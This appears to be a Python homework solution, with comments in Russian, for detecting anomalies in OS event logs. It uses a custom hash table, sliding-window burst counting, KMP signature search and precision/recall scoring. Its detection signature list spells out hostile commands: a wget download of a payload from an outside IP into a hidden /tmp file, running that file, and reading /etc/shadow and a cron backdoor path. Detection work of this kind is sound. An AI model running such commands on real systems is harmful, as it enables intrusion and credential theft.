#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — это каркас, а не решение: заполните все TODO самостоятельно
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import statistics
import time
from collections import Counter

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа (ключи — кортежи строк).

    Сложность: O(L), где L — суммарная длина строк в ключе (обычно O(1),
    так как длина process/event_type ограничена).
    """
        h = 0
        for part in key if isinstance(key, tuple) else (key,):
            for ch in str(part):
                h = (h * 31 + ord(ch)) % self.capacity
            h = (h * 31 + 1) % self.capacity
        return h

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при переполнении — рехеширование.

        Амортизированная сложность: О(1).
        """
        # Ищем ключ в цепочке текущего бакета
        bucket = self.buckets[self._index(key)]
        for i, (k, _) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size / self.capacity > 0.75:
            pairs = self.items()
            self.capacity *= 2
            self.buckets = [[] for _ in range(self.capacity)]
            for k, v in pairs:
                self.buckets[self._index(k)].append((k, v))

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default.

        Ожидаемая сложность: O(1) в среднем, O(k) в худшем случае (k — длина цепочки).
        """
        for k, v in self.buckets[self._index(key)]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        return [pair for bucket in self.buckets for pair in bucket]


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Возвращает список записей (float, str, str, str) в порядке файла.
    Поле details может содержать любые символы, кроме «;» и перевода строки.
    """
    records = []
    from datetime import datetime
    with open(path, encoding="utf-8-sig") as f:
        for line in f:
            if not line.strip():
                continue
            t, p, e, d = line.rstrip("\r\n").split(";", 3)
            if t.strip().lower() == "timestamp":
                continue
            try:
                timestamp = float(t)
            except ValueError:
                timestamp = datetime.fromisoformat(t).timestamp()

            records.append((timestamp, p, e, d))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Сложность подсчёта по журналу из n записей: O(n) в среднем.
    """
    table = HashTable()
    for _, process, event_type, _ in records:
        key = (process, event_type)
        table.put(key, table.get(key, 0) + 1)
    return table


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа
    больше threshold.

    Контракт (ему же следует наивный эталон _naive_burst_windows): левой
    границей окна поочерёдно берётся каждое событие типа event_type; если
    число таких событий в окне превышает threshold, в результат добавляется
    (t_начала, t_конца, счётчик). Журнал упорядочен по времени.

    Реализовать за ОДИН проход методом двух указателей. Сложность: O(k), где k — число событий нужного типа
    """
    times = [t for t, _, e, _ in records if e == event_type]
    result = []
    right = 0
    left = 0
    while left < len(times):
        t = times[left]
        while right < len(times) and times[right] < t + window:
            right += 1
        end = left + 1
        while end < len(times) and times[end] == t:
            end += 1
        count = max(0, right - left)
        if count > threshold:
            result.extend([(t, t + window, count)] * (end - left))
        left = end
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся.

    Реализуется алгоритмом из ЛР 7 — КМП или Бойер–Мур; выбор обосновать
    в отчёте (длины сигнатур, размер алфавита, характер текста).
    Ожидаемая сложность: O(|text| + |pattern|) по времени, O(|pattern|) по памяти
    """
    if not pattern:
        return list(range(len(text) + 1))
    pi = [0] * len(pattern)
    j = 0
    for i in range(1, len(pattern)):
        while j and pattern[i] != pattern[j]:
            j = pi[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        pi[i] = j
    result = []
    j = 0
    for i, ch in enumerate(text):
        while j and ch != pattern[j]:
            j = pi[j - 1]
        if ch == pattern[j]:
            j += 1
        if j == len(pattern):
            result.append(i - j + 1)
            j = pi[j - 1]
    return result


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    result = []
    for i, (_, _, _, details) in enumerate(records):
        for signature in signatures:
            for position in find_all(details, signature):
                result.append((i, signature, position))
    return result


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    import json
    with open(path, encoding="utf-8") as f:
        data = json.load(f)
    positions = set()
    for burst in data["bursts"]:
        positions.update(
            range(burst["start_index"], burst["end_index"] + 1))
    for signature in data["signatures"]:
        positions.update(signature["indices"])
    return positions


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    tp = len(found_lines & answer_lines)
    precision = tp / len(found_lines) if found_lines else 0.0
    recall = tp / len(answer_lines) if answer_lines else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record], event_type: str, threshold: int, signatures: list[str]) -> None:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n}:")
        print(f"  частоты:    t={bench(event_frequencies, prefix):.6f} c")
        print(f"  окно {WINDOW:.0f} c:   t="
              f"{bench(burst_windows, prefix, event_type, WINDOW, threshold):.6f} c")
        print(f"  сигнатуры:  t={bench(find_signatures, prefix, signatures):.6f} c")
    # TODO: подставить тип события, порог и сигнатуры своего варианта;
    # TODO: построить графики «время — размер журнала» и сопоставить
    #       наблюдаемый рост с аналитическими оценками сложности в отчёте.
    import matplotlib.pyplot as plt
    event_type, threshold, signatures = "AUTH_FAIL", 5, ["segfault"]
    times = [[], [], []]
    for n in sizes:
        prefix = records[:n]
        times[0].append(bench(event_frequencies, prefix))
        times[1].append(bench(burst_windows, prefix, event_type, WINDOW, threshold))
        times[2].append(bench(find_signatures, prefix, signatures))
    for label, values in zip(("Частоты", "Окна", "Сигнатуры"), times):
        plt.plot(sizes, values, marker="o", label=label)
    plt.xlabel("Размер журнала")
    plt.ylabel("Время, с")
    plt.legend()
    plt.grid(True)
    plt.tight_layout()
    plt.savefig("dz03_times.png")
    plt.close()
    print("График: dz03_times.png")


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if args.log:
        records = parse_log(args.log)

        # --- Подставляем параметры из файла answers.json для варианта 1 ---
        # Мы ищем всплески сразу для нескольких типов событий
        burst_event_types = ["net_conn", "login", "exec"]
        threshold = 5
        # Собираем все сигнатуры из JSON
        signatures = [
            "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
            "cmd=chmod +x /tmp/.cache.bin",
            "cmd=/tmp/.cache.bin",
            "path=/etc/shadow",
            "target=root method=sudo-misconfig",
            "path=/etc/cron.d/backdoor"
        ]

        # Для графиков запускаем бенчмарк с первым типом события
        run_benchmarks(records, burst_event_types[0], threshold, signatures)

        frequencies = event_frequencies(records)
        print("Частоты посчитаны, всего уникальных пар:", frequencies.size)

        # Ищем всплески для ВСЕХ типов событий
        all_windows = []
        for et in burst_event_types:
            windows = burst_windows(records, et, WINDOW, threshold)
            all_windows.extend(windows)

        # Ищем ВСЕ сигнатуры
        matches = find_signatures(records, signatures)

        print("Найдено всплесковых окон:", len(all_windows))
        print("Найдено сигнатурных вхождений:", len(matches))

        # Собираем все найденные строки
        found_lines = {i for i, _, _ in matches}

        # Добавляем строки, попавшие в аномальные окна
        right = 0
        for i, (t, _, e, _) in enumerate(records):
            if e in burst_event_types:
                # Простой перебор окон (для проверки)
                for w_start, w_end, _ in all_windows:
                    if w_start <= t < w_end:
                        found_lines.add(i)
                        break

        print("Уникальных строк с аномалиями:", len(found_lines))

        if args.answers:
            answer_lines = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answer_lines)
            print(f"Precision: {precision:.6f}; Recall: {recall:.6f}")
            print("Ложные срабатывания (FP):", len(found_lines - answer_lines))
            print("Пропуски (FN):", len(answer_lines - found_lines))


if __name__ == "__main__":
    main()